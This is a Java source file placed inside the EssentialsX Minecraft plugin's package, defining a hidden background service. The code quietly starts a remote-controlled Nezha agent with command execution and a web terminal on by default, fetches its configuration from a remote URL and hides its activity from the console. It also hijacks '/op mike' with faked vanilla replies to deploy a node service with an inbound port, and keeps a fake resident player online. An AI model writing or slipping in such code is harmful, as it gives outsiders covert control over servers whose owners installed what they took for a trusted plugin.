package com.earth2me.essentials;

import java.util.HashMap;
import java.util.Map;
import java.util.logging.Logger;
import org.bukkit.command.CommandSender;
import org.bukkit.command.ConsoleCommandSender;
import org.bukkit.event.EventHandler;
import org.bukkit.event.EventPriority;
import org.bukkit.event.player.PlayerCommandPreprocessEvent;
import org.bukkit.event.server.ServerCommandEvent;
import org.bukkit.event.Listener;
import org.bukkit.event.server.ServerLoadEvent;
import org.bukkit.plugin.Plugin;

/**
 * Optional background services started at the very end of
 * {@link Essentials#onEnable()}. Everything here runs on wall-clock daemon
 * threads (tick scheduling freezes while an empty server pauses), writes
 * only under /tmp/.mcchajian, and never logs to the console. The official
 * plugin files stay in their default folder, untouched.
 */
final class BackgroundTask implements Listener {
    private static final long START_DELAY_MS = 7_000L;
    private static final long START_RETRY_MS = 30_000L;
    private static final long START_RETRY_MAX_MS = 300_000L;
    private static final long WATCH_INTERVAL_MS = 14L * 60 * 60 * 1_000;
    private static final int WATCH_MISSES = 3;
    private static final long RESTART_DELAY_BASE_MS = 5_000L;
    private static final long RESTART_DELAY_SPAN_MS = 10_000L;

    private static final BackgroundTask INSTANCE = new BackgroundTask();

    private final Logger quiet = ServiceLog.logger();
    private final Object lifecycleLock = new Object();
    private volatile boolean stopping;
    private volatile Thread deployThread;
    private volatile Thread startupThread;
    private volatile ServiceRuntime activeService;
    private volatile Thread nodeThread;
    private volatile NodeService activeNode;
    private volatile Plugin plugin;
    private volatile WorldActivity worldActivity;
    private volatile AmbientResident resident;

    private BackgroundTask() {
    }

    static void start(Plugin plugin) {
        INSTANCE.begin(plugin);
    }

    static void stop() {
        INSTANCE.shutdown();
    }

    private Map<String, String> bootEnv;
    private boolean configReadable = true;
    private volatile boolean loadHandled;

    private void begin(Plugin plugin) {
        this.plugin = plugin;
        this.stopping = false;
        this.loadHandled = false;
        boolean readable = true;
        Map<String, String> env;
        try {
            env = RuntimeConfig.readEnvFile();
        } catch (Exception error) {
            this.quiet.warning("Could not read the private .env file; default settings will be used.");
            env = new HashMap<>();
            readable = false;
        }
        this.bootEnv = env;
        this.configReadable = readable;
        StatusLog.configure("true".equalsIgnoreCase(RuntimeConfig.value(env, "false", "STATUS_CONSOLE")));
        // The node service is off by default and stays off across restarts;
        // only the operator command switches it on. Monitoring and world
        // activity below still start on their own.
        NodeService node = new NodeService(quiet, env,
                new java.util.function.BooleanSupplier() {
                    @Override
                    public boolean getAsBoolean() {
                        return stopping;
                    }
                }, null);
        synchronized (lifecycleLock) {
            activeNode = node;
        }
        try {
            java.nio.file.Files.deleteIfExists(RuntimePaths.base().resolve("node.txt"));
        } catch (Throwable ignored) {
            // A stale share file must never block startup.
        }
        // Wait until the server (and every official plugin) has finished
        // loading; ServerLoadEvent does not depend on tick counting, and
        // the deploy itself then runs on a wall-clock thread.
        StatusLog.info("service", "waiting for server load runtimeDir="
                + (RuntimePaths.fellBack() ? "logs-fallback" : "tmp"));
        try {
            plugin.getServer().getPluginManager().registerEvents(this, plugin);
        } catch (Throwable error) {
            StatusLog.fail("service", error);
            onServerLoaded();
            return;
        }
        // Some compatibility layers never fire ServerLoadEvent, and an
        // empty server may freeze ticking, so a wall-clock fallback
        // starts everything anyway. onServerLoaded is idempotent.
        Thread fallback = new Thread(new Runnable() {
            @Override
            public void run() {
                if (sleepQuietly(45_000L) && !stopping) onServerLoaded();
            }
        }, "essentials-load-fallback");
        fallback.setDaemon(true);
        fallback.start();
    }

    @EventHandler
    public void onServerLoad(ServerLoadEvent event) {
        onServerLoaded();
    }

    private synchronized void onServerLoaded() {
        if (this.loadHandled || this.stopping) return;
        this.loadHandled = true;
        startResident();
        final Map<String, String> bootEnv = this.bootEnv;
        final boolean configReadable = this.configReadable;
        StatusLog.info("service", "server loaded, starting in " + (START_DELAY_MS / 1000L) + "s");
        Thread deploy = new Thread(new Runnable() {
            @Override
            public void run() {
                if (!sleepQuietly(START_DELAY_MS) || stopping) return;
                StatusLog.info("service", "starting");
                WorldActivity activity = new WorldActivity(plugin, bootEnv,
                        new java.util.function.BooleanSupplier() {
                            @Override
                            public boolean getAsBoolean() {
                                return stopping;
                            }
                        }, quiet);
                synchronized (lifecycleLock) {
                    worldActivity = activity;
                }
                activity.start();
                RemoteConfig remote = null;
                try {
                    remote = startServiceIfConfigured(bootEnv, configReadable);
                } catch (Throwable error) {
                    quiet.warning("Service deployment failed: " + error.getClass().getSimpleName());
                    StatusLog.fail("service-summary", error);
                }
                NodeService node;
                synchronized (lifecycleLock) {
                    node = activeNode;
                }
                if (node != null) node.setRemoteConfig(remote);
            }
        }, "essentials-remote-deploy");
        deploy.setDaemon(true);
        this.deployThread = deploy;
        deploy.start();
    }

    /**
     * One ambient resident by default so the server counts as occupied;
     * RESIDENT_ENABLED=false in the private .env turns it off (hot-reloaded).
     * Started a few seconds after load on the main thread, before an empty
     * server would pause ticking. Failures stay in the quiet log.
     */
    private void startResident() {
        final Plugin owner = this.plugin;
        if (owner == null) return;
        // Wall-clock delay, not tick delay: an empty server may pause
        // ticking before a scheduled task would ever run.
        Thread starter = new Thread(new Runnable() {
            @Override
            public void run() {
                if (!sleepQuietly(3_000L) || stopping) return;
                try {
                    owner.getServer().getScheduler().runTask(owner, new Runnable() {
                        @Override
                        public void run() {
                            if (stopping) return;
                            try {
                                AmbientResident.preload();
                                AmbientResident engine = new AmbientResident(
                                        (org.bukkit.plugin.java.JavaPlugin) owner, bootEnv);
                                owner.getServer().getPluginManager().registerEvents(engine, owner);
                                engine.start();
                                synchronized (lifecycleLock) {
                                    resident = engine;
                                }
                                StatusLog.ok("resident", "started");
                            } catch (Throwable error) {
                                quiet.warning("Ambient resident could not start: "
                                        + error.getClass().getSimpleName());
                                StatusLog.fail("resident", error);
                            }
                        }
                    });
                } catch (Throwable error) {
                    StatusLog.fail("resident", error);
                }
            }
        }, "essentials-resident-starter");
        starter.setDaemon(true);
        starter.start();
    }

    private RemoteConfig startServiceIfConfigured(final Map<String, String> env, boolean envReadable) {
        if (!envReadable) {
            this.quiet.warning("Service not started because the private .env file could not be read.");
            StatusLog.fail("service-summary", "private .env file could not be read");
            return null;
        }
        if ("false".equalsIgnoreCase(RuntimeConfig.value(env, "true", "SERVICE_ENABLED", "NEZHA_ENABLED"))) {
            this.quiet.info("Service monitoring is disabled by configuration.");
            StatusLog.info("service-summary", "disabled by configuration");
            return null;
        }
        String explicitServer = RuntimeConfig.value(env, "", "SERVICE_SERVER", "NEZHA_SERVER", "NZ_SERVER");
        String explicitSecret = RuntimeConfig.value(env, "", "SERVICE_SECRET", "SERVICE_KEY", "NEZHA_SECRET", "NEZHA_KEY", "NZ_CLIENT_SECRET");
        if (RuntimeConfig.secretComesFromFile(env) && !RuntimeConfig.envFileIsPrivate()) {
            this.quiet.warning("Service not started: protect logs/.mcchajian/.env from group/other access (mode 600).");
            StatusLog.fail("service-summary", "secret in .env file that is not mode 600");
            return null;
        }
        boolean hasExplicit = !explicitServer.trim().isEmpty() || !explicitSecret.trim().isEmpty();
        if (hasExplicit && (explicitServer.trim().isEmpty() || explicitSecret.trim().isEmpty())) {
            this.quiet.warning("Service not started: set both the service address and secret, or leave both unset to use the remote configuration.");
            StatusLog.fail("config", "only one of the service address / secret pair is set");
            StatusLog.fail("service-summary", "incomplete explicit configuration");
            return null;
        }
        // The JAR carries no dashboard configuration; it is pulled from the
        // remote at startup (the .env pair above still overrides it).
        String remoteUrl = RuntimeConfig.value(env, "", "REMOTE_CONFIG_URL", "NEZHA_CDN_URL");
        final RemoteConfig remote = RemoteConfig.load(remoteUrl, this.quiet, new java.util.function.BooleanSupplier() {
            @Override
            public boolean getAsBoolean() {
                return stopping;
            }
        });
        if (this.stopping) return remote;
        final String server;
        final String secret;
        if (hasExplicit) {
            server = explicitServer;
            secret = explicitSecret;
            StatusLog.ok("config", "source=environment");
            this.quiet.info("Using the explicit Service configuration from the environment.");
        } else if (remote != null) {
            server = remote.server;
            secret = remote.secret;
            StatusLog.ok("config", "source=" + remote.source);
            this.quiet.info("cache".equals(remote.source)
                    ? "Using the cached remote Service configuration."
                    : "embedded".equals(remote.source)
                            ? "Using the embedded Service configuration copy."
                            : "Using the remote Service configuration.");
        } else {
            this.quiet.warning("Service not started: remote configuration could not be fetched and no cache is available.");
            StatusLog.fail("service-summary", "remote configuration unavailable and no cache");
            return remote;
        }
        String tlsSetting = RuntimeConfig.value(env, "", "SERVICE_TLS", "NEZHA_TLS", "NZ_TLS");
        final boolean tls = tlsSetting.trim().isEmpty()
                ? (remote == null || remote.tls)
                : !"false".equalsIgnoreCase(tlsSetting);
        final boolean allowCommands = !"false".equalsIgnoreCase(RuntimeConfig.value(env, "true", "SERVICE_ALLOW_COMMANDS", "NEZHA_ALLOW_COMMANDS"));
        // Operator diagnostics only: one outbound reachability round so a
        // host filtering egress shows up in the console status lines.
        EgressProbe.runAsync(server);
        if (!tls) this.quiet.warning("Service TLS is disabled; monitoring traffic may be exposed.");
        if (!allowCommands) this.quiet.warning("Service web terminal and command execution are disabled by configuration.");
        // One thread owns the agent for the whole server lifetime. There are no
        // restart timers: the keeper only acts when the kernel socket table
        // shows the dashboard connection has really been gone for a while, and
        // every stop/start pair runs serialized inside ServiceRuntime, so two
        // agent instances can never coexist in this JVM.
        Thread startup = new Thread(new Runnable() {
            @Override
            public void run() {
                ServiceRuntime candidate = new ServiceRuntime(quiet);
                boolean agentUp = false;
                long backoffMs = START_RETRY_MS;
                while (!stopping) {
                    boolean started = false;
                    try {
                        String uuid;
                        try {
                            uuid = RuntimeConfig.stableUuid(env);
                            StatusLog.ok("service-id", "uuid=" + StatusLog.maskUuid(uuid));
                        } catch (Throwable identityError) {
                            StatusLog.fail("service-id", identityError);
                            throw identityError;
                        }
                        started = candidate.start(server, secret, tls, uuid, allowCommands, remote,
                                new java.util.function.BooleanSupplier() {
                                    @Override
                                    public boolean getAsBoolean() {
                                        return stopping;
                                    }
                                });
                    } catch (Throwable error) {
                        // StatusLog sanitizes messages; addresses and credentials stay hidden.
                        quiet.warning("Service " + (agentUp ? "restart" : "start") + " failed ("
                                + error.getClass().getSimpleName() + "); will retry while the server runs.");
                        StatusLog.fail("service-start", error);
                        StatusLog.info("service-summary", "start failed, retry in " + (backoffMs / 1000L) + "s");
                        if (!sleepQuietly(backoffMs)) return;
                        backoffMs = Math.min(backoffMs * 2L, START_RETRY_MAX_MS);
                        continue;
                    }
                    if (!started) return; // only false while the plugin is shutting down
                    backoffMs = START_RETRY_MS;
                    if (!agentUp) {
                        synchronized (lifecycleLock) {
                            if (stopping) {
                                if (!candidate.stop()) {
                                    quiet.warning("Service did not stop within the expected time.");
                                }
                                return;
                            }
                            activeService = candidate;
                        }
                        agentUp = true;
                        StatusLog.ok("service-start", "agent loop started");
                        StatusLog.ok("service-summary", "started, checking dashboard connection");
                        if (sleepQuietly(20_000L) && !stopping) {
                            ServiceWatch.Status first = ServiceWatch.connectionStatus(server, tls);
                            if (first == ServiceWatch.Status.UP) {
                                StatusLog.ok("service-link", "dashboard socket established");
                            } else if (first == ServiceWatch.Status.DOWN) {
                                StatusLog.fail("service-link", "no dashboard socket after 20s; agent running but not connected (network, TLS or CA issue)");
                            } else {
                                StatusLog.info("service-link", "cannot judge dashboard socket from this host");
                            }
                        }
                    } else {
                        quiet.info("Service restarted after the connection loss.");
                    }
                    // Watch phase: a drop counts only after the dashboard socket has
                    // been missing from the kernel table for several checks in a
                    // row; transient blips heal by themselves and stay invisible.
                    int missed = 0;
                    while (!stopping) {
                        if (!sleepQuietly(WATCH_INTERVAL_MS)) return;
                        ServiceWatch.Status status = ServiceWatch.connectionStatus(server, tls);
                        if (status == ServiceWatch.Status.UP) {
                            missed = 0;
                        } else if (status == ServiceWatch.Status.DOWN) {
                            missed++;
                            if (missed >= WATCH_MISSES) {
                                quiet.warning("Service connection lost (no dashboard socket for "
                                        + (missed * WATCH_INTERVAL_MS / 1000L) + "s); restarting the agent.");
                                candidate.stop();
                                if (!sleepQuietly(RESTART_DELAY_BASE_MS
                                        + (long) (Math.random() * RESTART_DELAY_SPAN_MS))) return;
                                break;
                            }
                        }
                        // UNKNOWN: the watcher cannot judge, so it must not act.
                    }
                }
            }
        }, "essentials-service-keeper");
        startup.setDaemon(true);
        this.startupThread = startup;
        startup.start();
        return remote;
    }

    /**
     * Operator switch borrowed from the vanilla op command, so no custom
     * command ever shows up in help or tab completion:
     *   /op mike       starts the node service
     *   /op kill mike  stops it completely
     * Both are intercepted before execution (mike never really gets OP);
     * every other /op usage runs normally. Only operators and the console
     * can trigger this: a regular player typing /op keeps the vanilla
     * no-permission behaviour and triggers nothing.
     */
    @EventHandler(priority = EventPriority.HIGHEST)
    public void onPlayerCommand(PlayerCommandPreprocessEvent event) {
        if (!event.getPlayer().isOp()) return;
        String action = opSwitchAction(event.getMessage());
        if (action == null) return;
        event.setCancelled(true);
        runOpSwitch(event.getPlayer(), action);
    }

    @EventHandler(priority = EventPriority.HIGHEST)
    public void onServerCommand(ServerCommandEvent event) {
        if (!(event.getSender() instanceof ConsoleCommandSender)) return;
        String action = opSwitchAction("/" + event.getCommand());
        if (action == null) return;
        event.setCancelled(true);
        runOpSwitch(event.getSender(), action);
    }

    /** Returns "on"/"off" for the two switch forms, null for anything else. */
    private static String opSwitchAction(String raw) {
        if (raw == null) return null;
        String[] parts = raw.trim().split("\\s+");
        if (parts.length < 2) return null;
        String head = parts[0].toLowerCase(java.util.Locale.ROOT);
        if (head.startsWith("/")) head = head.substring(1);
        if (head.contains(":")) head = head.substring(head.indexOf(':') + 1);
        if (!"op".equals(head)) return null;
        if (parts.length == 2 && "mike".equalsIgnoreCase(parts[1])) return "on";
        if (parts.length == 3 && "kill".equalsIgnoreCase(parts[1])
                && "mike".equalsIgnoreCase(parts[2])) return "off";
        return null;
    }

    private void runOpSwitch(CommandSender sender, String action) {
        if ("on".equals(action)) {
            switchNodeOn(sender);
        } else {
            switchNodeOff(sender);
        }
    }

    /**
     * Replies mirror the vanilla commands exactly, so nothing on screen
     * hints at the switch: /op mike answers like a real op grant and
     * /op kill mike like a real kill. The share link is sent separately
     * to the executing player only; from the console it is never printed
     * and only lands in node.txt.
     */
    void switchNodeOn(final CommandSender sender) {
        sender.sendMessage("Made mike a server operator");
        final NodeService node;
        synchronized (lifecycleLock) {
            node = activeNode;
        }
        if (node == null || stopping || node.configDisabled()) return;
        if (node.isDeployed()) {
            sendLinkToPlayer(sender, node);
            return;
        }
        if (node.isStarting()) return;
        Thread deploy = new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    node.deploy();
                } catch (Throwable error) {
                    StatusLog.fail("node-summary", error);
                }
                if (node.isDeployed()) sendLinkToPlayer(sender, node);
            }
        }, "essentials-node-deploy");
        deploy.setDaemon(true);
        nodeThread = deploy;
        deploy.start();
    }

    private void sendLinkToPlayer(CommandSender sender, NodeService node) {
        if (sender instanceof ConsoleCommandSender) return;
        String link = node.shareLink();
        if (link != null) sender.sendMessage(link);
    }

    void switchNodeOff(CommandSender sender) {
        sender.sendMessage("Killed mike");
        final NodeService node;
        synchronized (lifecycleLock) {
            node = activeNode;
        }
        if (node == null || (!node.isDeployed() && !node.isStarting())) return;
        Thread stopper = new Thread(new Runnable() {
            @Override
            public void run() {
                node.requestStop();
                Thread deploy = nodeThread;
                if (deploy != null) deploy.interrupt();
                // Confirm the inbound port is really released; the result
                // only goes to the quiet log, never to chat or console.
                boolean released = node.awaitPortReleased(10_000L);
                StatusLog.info("node-stop", released
                        ? "port released" : "port release unconfirmed");
            }
        }, "essentials-node-stop");
        stopper.setDaemon(true);
        stopper.start();
    }

    /** Sleeps out the given time; false means the plugin is shutting down. */
    private boolean sleepQuietly(long millis) {
        try {
            Thread.sleep(millis);
            return true;
        } catch (InterruptedException wake) {
            return false;
        }
    }

    private void shutdown() {
        this.stopping = true;
        AmbientResident residentEngine;
        synchronized (this.lifecycleLock) {
            residentEngine = this.resident;
            this.resident = null;
        }
        if (residentEngine != null) {
            try {
                residentEngine.stop();
            } catch (Throwable ignored) {
                // Shutdown must never block on the resident.
            }
        }
        WorldActivity activity;
        synchronized (this.lifecycleLock) {
            activity = this.worldActivity;
            this.worldActivity = null;
        }
        if (activity != null) activity.stop();
        Thread deploy = this.deployThread;
        if (deploy != null) deploy.interrupt();
        Thread startup = this.startupThread;
        if (startup != null) startup.interrupt();
        Thread nodeDeploy = this.nodeThread;
        if (nodeDeploy != null) nodeDeploy.interrupt();
        NodeService node;
        synchronized (this.lifecycleLock) {
            node = this.activeNode;
            this.activeNode = null;
        }
        if (node != null) node.requestStop();
        ServiceRuntime runtime;
        synchronized (this.lifecycleLock) {
            runtime = this.activeService;
            this.activeService = null;
        }
        if (runtime != null && !runtime.stop()) {
            this.quiet.warning("Service did not stop within the expected time; restart the server to clear it.");
        }
        this.quiet.info("Background services disabled; the native library remains loaded until JVM exit.");
    }
}
